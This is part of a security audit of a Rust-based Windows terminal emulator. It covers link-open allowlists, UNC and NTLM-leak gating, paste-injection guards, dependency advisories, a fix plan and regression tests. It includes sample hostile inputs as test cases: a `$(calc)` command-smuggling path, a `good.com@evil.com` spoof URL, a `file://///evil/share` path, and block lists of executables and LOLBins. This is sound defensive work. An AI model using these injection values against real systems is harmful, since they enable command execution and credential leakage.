- **`ttf-parser` 0.25.1** (RUSTSEC-2026-0192, unmaintained), pulled in by `fontdb` 0.23 / `owned_ttf_parser`. It parses installed fonts, not PTY payload. No patched release exists. Upstream points at `skrifa`.
- **`xml-rs` 0.8.28** (RUSTSEC-2022-0048, unmaintained), only through `gl_generator`, a build-time dependency of `glow`. It does not parse terminal data.

Not vulnerabilities in this tree, recorded so the next `cargo audit` is not a surprise:

- `arrayref` is locked at **0.3.9**, which RUSTSEC-2026-0260 marks unaffected. The malicious release was 0.3.10 (yanked the same day, 2026-08-20). Do not bump it blindly.
- `memmap2` is **0.9.11**, the patched floor for RUSTSEC-2026-0186.
- `nix` 0.28.0, `base64` 0.22.1 / 0.23.0, `image` 0.25.10, `anyhow` 1.0.104, `quick-xml` 0.41.0, `shlex` 2.0.1, and the other matched crates sit in their patched ranges.
- No RustSec advisory in that database names `alacritty_terminal`, `vte`, `winit`, `wgpu`, `portable-pty`, or `arboard`.

`rustybuzz` is unmaintained (RUSTSEC-2026-0206) and is **not** in `Cargo.lock`. M20 removed it. Leave it out.

## What was reviewed and is in decent shape

These were looked at because they are the usual terminal bugs. They are not findings.

- **No listener.** No TCP socket, named pipe server, HTTP client, or update downloader in first-party code. "Agent-ready" is the cockpit UI plus Claude-mode BiDi. Bayan does not call a model, so terminal output is not a prompt-injection sink into an LLM. The cockpit spoof in BAYAN-012 is the whole of that surface.
- **OSC 52 read** is ignored (test above). A remote program cannot pull the clipboard back through the PTY via this scanner.
- **OSC window-title injection** does not reach the Win32 title (BAYAN-012).
- **OSC 8 and implicit links open, on a short allowlist.** Ctrl+click reads `Cell::hyperlink` (the bytes are not parsed again) or a scanned `http`/`https` URL or `path:line`. `link::click_owner` runs before `mouse::Route::press`, and `overlay_blocks_mouse` blocks the click. The open is:
  - `http` and `https` only, via `ShellExecuteW` with the URI as the single `lpFile`. `javascript:`, `ms-*`, `search-ms:`, `data:`, and any other scheme are refused on a card. That card is red, titled `رابط مرفوض`, and both Enter and Esc dismiss it (`Enter يغلق`). Neither opens.
  - A URL with userinfo (`good.com@evil.com`) does not open on the click. The tooltip and the card lead with the real host (the part after the last `@`). A non-ASCII host always confirms too, and the card shows the punycode form (`münchen.example` → `xn--mnchen-3ya.example`); Enter opens that ASCII URI. The confirm card is a different color, titled `تأكد قبل الفتح`, and its keys say `Enter يفتح` / `Enter opens`. An already-ASCII punycode host (`xn--…`) opens without the card.
  - `file` URIs become a local drive path through `term::accept_local_cwd` / `unc_or_device` **before** `exists`. `file://///evil/share`, a percent-encoded `\\server\share`, `\\?\`, `\\.\`, and `\??\` are refused. A stat of those paths would open SMB and can leak NTLM. The same gate rejects a comma or a quote, a `\\` or `//` anywhere in the path, a colon after the drive letter (an alternate data stream: `a.txt:evil.exe`, `evil.exe::$DATA`), and `..` that climbs past the drive root. `..` that stays on the drive is normalized (`C:\a\..\b` → `C:\b`). OSC 7 should call this function; there is not a second checker.
  - Association-open (`ShellExecuteW` `"open"`) is an allowlist, not a blocklist: `.txt` `.md` `.log` `.json` `.csv` `.pdf` `.png` `.jpg` `.jpeg` `.gif` `.webp` `.bmp` `.svg`. Everything else, including no extension and a custom PATHEXT entry, is revealed in Explorer. The old blocklist (PATHEXT's `.com` `.exe` `.bat` `.cmd`, plus `.lnk` `.url` `.hta` `.scr` `.msi` `.ps1` `.js` `.msc` `.chm` `.jar` `.msix` `.appx` `.iso` `.vhd` and the rest of that fixture) is tests only: each one must reveal or refuse, never `"open"`.
  - Before that classification, an existing path is expanded with `GetLongPathNameW` and both the UNC gate and the allowlist run again on the long path. `X~1.APP` can be the short name of `x.appref-ms`. A `~` component that cannot be expanded is revealed, including when the file is missing. A long path that is UNC is refused and is not statted.
  - `path:line` never association-opens the file, including source files. It is a `Command` argument vector (`editor`, or `code.exe` looked up on the link thread — a `.cmd` is not spawned, and `cmd` / `powershell` / `mshta` / `wscript` / `cscript` / `rundll32` / `regsvr32` / `msiexec` / `mmc` / `hh` are not editors). With no editor the folder opens as `%WINDIR%\explorer.exe` (or `C:\Windows\explorer.exe` when `WINDIR` is unset or is not a local `Windows` directory) and the single raw argument `/select,"<path>"` (`CommandExt::raw_arg`, not a split argv). A relative path with no pane cwd is refused rather than resolved against Bayan's process cwd. A missing file with no `~` is the refuse card, not a launch.
  - Control characters and bidi overrides are refused before and after percent-decoding, including U+00AD, U+034F, U+2061–2064, U+FFF9–FFFB, and tag characters U+E0000–E007F. A stray `%` (`http://a/100%`) is a literal percent, not a control character. Targets longer than 2048 bytes are refused. `{file}` `{line}` `{col}` are substituted in one pass, and the path handed to the editor is an absolute drive path.
  - `exists`, `find_code_exe`, `GetLongPathNameW`, `ShellExecuteW`, and the editor/`explorer` spawn run on a `bayan-link` thread so a disconnected network drive cannot freeze the window. That thread calls `CoInitializeEx(COINIT_APARTMENTTHREADED)` before `ShellExecuteW`. Scheme, UNC, ADS, comma, and `..` refusals are decided on the UI thread, with no syscall. A PTY wakeup clears the link hover for that pane so the tooltip and the click target cannot disagree. HIDDEN cells are not part of a clickable span.
- **Scrollback** is clamped to 100..=100_000 (`src/config.rs:156`). Marks are trimmed at 2000 (`src/term.rs:289`).
- **The glyph atlas** stops at 8 pages (`src/render.rs:306`, 16 MB each) and resets. The shaped-run cache is generational with `CACHE_CAP` 4096 (`src/render.rs:780`).
- **Shell spawn is argv, not `cmd /c`.** `CommandBuilder::new(prog)` plus `cmd.arg` (`src/term.rs:563`). A `shell` value of `powershell.exe -NoProfile` does not go through a second shell. The user-controlled config can still name any executable; that is the config file's job.
- **The oh-my-posh path injected at PowerShell startup is single-quoted.** **Tested:** `C:\themes\o'$(calc).omp.json` becomes `'C:\themes\o''$(calc).omp.json'`, which is the correct PowerShell literal escape. BAYAN-005 is the other writer, the profile rewriter, which does not do this.
- **Bracketed-paste breakout** via an embedded `\x1b[201~` is stripped when the mode is on (existing `paste_normalizes_newlines_and_blocks_injection` test). BAYAN-002 is that the default shell never turns the mode on, and CR skips the confirm.
- **Plugin JSON** that is malformed is skipped and does not panic (existing tests in `plugins.rs`). Isolation of a bad theme is real. The gap is the `send` field (BAYAN-007), not the loader.
- **Lock order.** The reader takes `term` then `meta`. `Session::fill_frame` takes the same order to fill the pane's frame photograph; the draw path, screen reader, cockpit, and scrollbar read the photograph without locks (2026-11-27). `jump_command` takes `term` then `meta`. No inversion found. Line numbers in this section are as of the 2026-10-31 audit and have drifted.
- **`unsafe` review.** Five sites, none taking PTY bytes:
  - `toast.rs:54` zeroes `NOTIFYICONDATAW`, sets `cbSize` and the fields it uses, then calls `Shell_NotifyIconW`. Ordinary Win32.
  - `shells.rs:68` `GetShortPathNameW` into a 260-unit buffer; `n == 0` or `n >= len` falls back to the long path. The length check is right.
  - `main.rs:53` `MessageBeep`.
  - `main.rs:2197` `RegisterHotKey` for Ctrl+Alt+backtick. The return value is ignored, so a taken hotkey fails silently. Not a memory bug.
  - `main.rs:2850` the winit msg hook dereferences the `MSG` pointer winit documents as valid for the callback. No null check. Acceptable if winit's contract holds.
  - `main.rs:680` `SetWindowLongPtrW` / `SetLayeredWindowAttributes` for the opacity setting. The alpha is clamped (`config.rs:171`).
  - `link.rs` `GetLongPathNameW` into a 32768-unit buffer on the link thread; `n == 0` or `n >= len` is "could not expand", and a `~` component then reveals instead of association-opening. `CoInitializeEx(COINIT_APARTMENTTHREADED)` on that same thread before `ShellExecuteW`; the HRESULT is ignored (`S_FALSE` / `RPC_E_CHANGED_MODE` are both fine). `ShellExecuteW` itself takes the URI or path as `lpFile` only.

## Non-security improvements

**Performance**

- `shells::detect` runs `wsl.exe -l -q` on every settings paint and every shell-cycle click (`shell_choices` → `detect`). Cache it for the process, or refresh on a timer.
- BAYAN-006 blocks the UI thread. Even after the security cap, previews should be async.
- The PTY reader holds both mutexes for the whole `parser.advance` of up to 64 KiB (`src/term.rs:628`). A heavy frame cannot paint until the parse finishes. Parse into a side buffer and take the locks only to commit.
- Differential redraw skips the GPU submit when the quad bytes match (`README` M14) but still walks every visible cell and builds the vertex `Vec` first. A generation counter on the grid would skip that too. Do not "fix" this by invalidating state every frame; the shaped-run cache and the idle-frame skip are load-bearing (see `CLAUDE.md`).
- `prof::mark` on the key path formats a string and checks the environment on every keystroke even when profiling is off (`src/main.rs:194` is cheap; the call site at `src/main.rs:2642` still builds the `format!` argument before `mark` returns). Build the line inside `mark`.

**Correctness**

- `is_under` (`src/term.rs:53`) does not understand `\\?\C:\Windows\…`. A launcher directory in the extended form can still start a shell in System32. The same helper should be what BAYAN-003 uses, after it learns both prefixes.
- `GetShortPathNameW` falling back to a long path reintroduces the ConPTY-breaks-on-spaces bug the short path exists to avoid (`src/shells.rs:69`). Surface the failure instead of spawning a shell that cannot take input.
- `Session::resize` casts `rows`/`cols` to `u16` (`src/term.rs:678`). Realistic windows fit. A pathological size truncates.
- The shell-label unit test asserts every detected name is ≤ 20 characters (`src/shells.rs:180`). A legitimate long WSL distro name fails the suite on that machine. Truncate for display, and stop failing CI-shaped tests on host inventory.
- `README.md` M4 said OSC 9;9 updates the window title. `update_title` does not. The README is the project log, so that entry hid BAYAN-012 until it was corrected on 2026-12-03.

**Structure**

- OSC 52 and OSC 9;9 are parsed a second time beside `alacritty_terminal`, which already emits `ClipboardStore` and `Title`. The second parser is how BAYAN-001 ignores the library's policy knob. Handle the library events, or share one limit (terminator required, max bytes) between them.
- `toast.rs`, the Win32 parts of `main.rs`, and `build.rs` are not behind `cfg(windows)` in a way that lets `cargo check` run elsewhere. The pure modules (`bidi`, `keys`, the scanners, config parsing) could live in a target-independent crate so the guards in this audit stay in `cargo test` on Linux. CI is right that the full app is Windows-only; the logic that just failed review is not.
- Debug hooks in release builds (BAYAN-010) make the "build, launch, screenshot" loop easy and also ship to users. Split them.
- There is no `SECURITY.md`, no `cargo deny`, and no audit step in CI. BAYAN-009 is the place to add the last of those, once the runner's `cargo-audit` can read CVSS 4.0 advisories.
- Clippy is informational (`ci.yml` does not pass `-D warnings`). That is a stated choice for `bidi.rs`. Do not turn warnings-as-errors on blindly; do deny the lints that hide real bugs (`unwrap_used` on non-test code would have flagged BAYAN-015).

## Prioritized fix plan

1. **BAYAN-001 and BAYAN-002 together.** They are one pastejack. Gate OSC 52 (default off, focus, terminator, size cap) and teach the paste guard that CR is Enter. Turn bracketed paste on in `PS_MARKS`. This is the remote-output bug; do it first.
2. **BAYAN-003.** Filter cwd to a local drive-letter path before `is_dir`, before `cmd.cwd`, and before `session.json`. This is the credential-leak bug and it survives a restart.
3. **BAYAN-004.** Shell-specific literal quoting for drops, and do not drop into a non-shell reader.
4. **BAYAN-005 and BAYAN-006.** One allowlist for theme stems. Single-quote the profile path. Move preview off the UI thread with a timeout and an output cap.
5. **BAYAN-007.** Paste-guard plugin `send`, and visually separate plugin rows from built-ins.
6. **BAYAN-008.** Stop round-tripping argv through a command string. Pass the distro name as one argument.
7. **BAYAN-009.** `permissions: contents: read`, SHA-pin the three actions.
8. **The Lows, in this order:** debug hooks out of release (010), `is_bindable` on load (011), neutral toast when the exit code is missing (013), cap restored tabs and kill children on quit (014), bidi stripping on chrome strings (012), `split_command` only at a trailing `.exe` (016), non-poisoning locks (015).
9. **Keep `ttf-parser` on a watch list** (017). Do not add `rustybuzz` back. Do not bump `arrayref` off 0.3.9 without reading RUSTSEC-2026-0260.

## Tests worth promoting

The scratch harness is throwaway. The High-finding assertions now live next to the existing `term.rs` / `config.rs` tests:

- `paste_guard_treats_cr_and_controls_as_dangerous` — CR, a CR burst under 2000 bytes, NEL, U+2028/U+2029, ESC, and the character-counted size cap.
- `osc52_requires_a_terminator_and_never_reads` — no BEL/ST means `None`, `?` stays `None`, 64 KiB decode backstop, `allow_osc52_write` is off unless copy is enabled, the window is focused, and the pane is the focused one.
- `osc52_visible_cap_is_the_scan_buffer` — one read holds 49146 decoded bytes (~48 KiB); with the 4 KiB carry, 52218 (~51 KiB).
- `osc52_copy_is_off_unless_explicitly_enabled` — only the config string `"copy"` opts in. `"paste"` and `"read"` do not.
- `local_cwd_rejects_unc_and_device_paths` — `scan_cwd` / `accept_local_cwd` return `None` for `\\…`, `//…`, `\\?\…`, `\??\…`, DOS device names, ADS, and bidi controls, and a later UNC report does not replace a good cwd.
- `cwd_reports_only_at_the_prompt` — OSC 7 and OSC 9;9 are stored only when no command is running and the pane is not on the alt screen. A report that follows OSC 133 D in the same read is still stored.
- `osc133_a_and_d_reset_bidi_and_idle_ignores_it` — BDSM/SCP from command output do not survive OSC 133 A or D, and the same bytes at the prompt are ignored.
- `esc_esc_c_and_esc_c0_c_are_ris`, `double_alt_screen_toggle_in_one_chunk_resets`, `filter_matches_vte_on_random_streams` — RIS and alt-screen detection follow vte, including a double toggle in one read.
- `resize_clears_scp_stamps_and_keeps_mode` — SCP stamps do not survive a resize.
- `esc_high_byte_then_c_is_ris` — a byte >= 0x80 between ESC and `c` is ignored, the way vte stays in Escape, so the sequence is RIS.
- `colon_subparam_on_alt_screen_resets_bidi` — `?1049:0` is still mode 1049.
- `bdsm_that_ends_an_osc_does_not_swallow_text` — stripping BDSM or SCP closes the OSC it terminated, and the following text is printed.
- `kitty_query_reply_survives_merged_chunks` — `merge_chunk` keeps `pty_replies` when the BiDi filter splits a read around BDSM.
- `spoofed_133_d_does_not_accept_osc7_without_the_nonce` — OSC 7 after a command is stored only once OSC 133 A carries the session nonce. A spoofed `133;D` does not clear `running_cmd` and does not authorize the report. Idle OSC 7 still does.
- `paste_and_enter_in_one_chunk_still_requires_the_osc7_nonce`, `home_then_enter_still_requires_the_osc7_nonce`, `wrapped_command_still_requires_the_osc7_nonce` — Enter at the prompt sets `cmd_pending` when the command text is not captured. OSC 7 stays nonce-gated until a trusted 133 A or D. A spoofed D does not clear the flag.
- `local_cwd_rejects_spaced_superscript_and_dollar_devices` — `COM0`, `LPT0`, superscript COM/LPT digits, `CONIN$`, `CONOUT$`, `CLOCK$`, and `CON .txt`.

## QA review of BDSM/SCP and OSC 7

These sit on top of the findings above. They are the fixes from the review of `ee36307`.

- **Command output must not stick.** BDSM and SCP are recorded only while `running_cmd` is set or the pane is on the alternate screen. OSC 133 A and OSC 133 D both call `BidiState::reset`. The painter and the hit-test use `for_display`, which ignores explicit mode and SCP stamps once the command has ended and the primary screen is back. `honor_bdsm` stays true.
- **The filter matches vte 0.15 on ESC.** A second ESC restarts the sequence, and C0 other than CAN/SUB is executed without leaving Escape, so `ESC ESC c` and `ESC <C0> c` are RIS. CAN and SUB still cancel. Inside CSI, other C0 pass through and the sequence continues, and DEL / bytes above 0x7E are ignored, so an alt-screen CSI with a C0 in it is still that CSI.
- **Alt screen is every CSI, not the net mode.** `?1049`, `?47`, and `?1047` inside one read reset bidi even when a second sequence toggles the mode back to where it started. alacritty only flips `ALT_SCREEN` for 1049; 47 and 1047 still reset bidi.
- **Cwd reports are prompt-only.** OSC 7 and OSC 9;9 are accepted only when `running_cmd` is empty and the pane is not on the alt screen, judged at each sequence as the slice is scanned. OSC 133 A/D earlier in the same slice clear the running flag, which is why the prompt wrapper (D, then A, then 9;9, then 7) still updates the directory. A rejected report does not replace a stored one. The directory is what `file:line` links resolve against, and cmd searches it before PATH.
- **Spawn stays off the network.** The string gate does not touch the disk. `usable_spawn_dir` then rejects `DRIVE_REMOTE` via `GetDriveTypeW` on the drive root, and a reparse point via `GetFileAttributesW`, without `canonicalize`.
- `dropped_paths_are_quoted_for_the_running_shell` — `$(calc)` is a single-quoted literal for PowerShell, Git Bash, and WSL; cmd quotes `&` and refuses `%`.

Still worth adding with the Medium fixes:

- `rewrite_config` refuses a theme stem outside `[A-Za-z0-9._-]`.
- `split_command("wsl.exe -d My Distro")` keeps `My Distro` as one argument, once detection stores real argv.
